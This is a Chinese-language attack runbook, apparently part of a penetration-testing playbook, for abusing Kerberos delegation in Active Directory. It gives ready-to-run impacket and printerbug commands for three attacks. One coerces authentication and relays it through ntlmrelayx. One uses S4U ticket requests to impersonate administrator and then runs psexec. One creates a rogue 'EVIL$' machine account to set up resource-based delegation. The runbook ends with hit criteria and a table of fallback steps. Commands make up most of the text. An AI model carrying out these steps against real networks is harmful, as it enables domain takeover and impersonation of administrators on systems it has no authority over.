# 委派

## 非约束委派

```bash
# 找配置了 TRUSTED_FOR_DELEGATION 的机器/账号
impacket-findDelegation DOMAIN/USER:PASSWORD -dc-ip DC

# 强制目标机器认证到受控主机（打印机 bug / PetitPotam / DFSCoerce）
python printerbug.py DOMAIN/USER:PASSWORD@TARGET LISTENER_IP
# 受控主机上抓 TGT
impacket-ntlmrelayx -t ldap://DC --delegate-access
```

拿到 TGT 后用 `KRB5CCNAME` 导入，访问目标上的服务。

## 约束委派

需要目标账号可控，且配置了 `msDS-AllowedToDelegateTo`。

```bash
# S4U2Self + S4U2Proxy
impacket-getST -spn SPN -impersonate administrator DOMAIN/SVC_USER:PASSWORD -dc-ip DC
export KRB5CCNAME=administrator.ccache
impacket-psexec DOMAIN/administrator@TARGET -k -no-pass
```

## 基于资源的约束委派（RBCD）

前提：对目标机器对象有写权限（如 `GenericWrite`）。

```bash
# 1. 创建机器账号（MachineAccountQuota > 0）
impacket-addcomputer DOMAIN/USER:PASSWORD -computer-name EVIL$ -computer-pass Pass123 -dc-ip DC

# 2. 配置 RBCD
impacket-rbcd -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write DOMAIN/USER:PASSWORD -dc-ip DC

# 3. 取票据
impacket-getST -spn cifs/TARGET -impersonate administrator DOMAIN/EVIL$:Pass123 -dc-ip DC
```

## 判定

- 取得目标服务的票据并成功访问 → 命中
- 票据报 `KDC_ERR_BADOPTION`：委派未配置或 SPN 不匹配
- RBCD 写入失败：检查对象 ACL 与 `MachineAccountQuota`

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 无法强制认证 | 换协议触发（DFSCoerce / MSEven / WebDAV） |
| 票据可用但服务拒绝 | 检查目标服务是否要求 PAC 或 SMB 签名 |
| 机器账号建不了 | 找已有机器账号或转 ACL 路径 |
| 委派链断 | 记录到哪一跳，转 `rift-acl` 找写权限 |
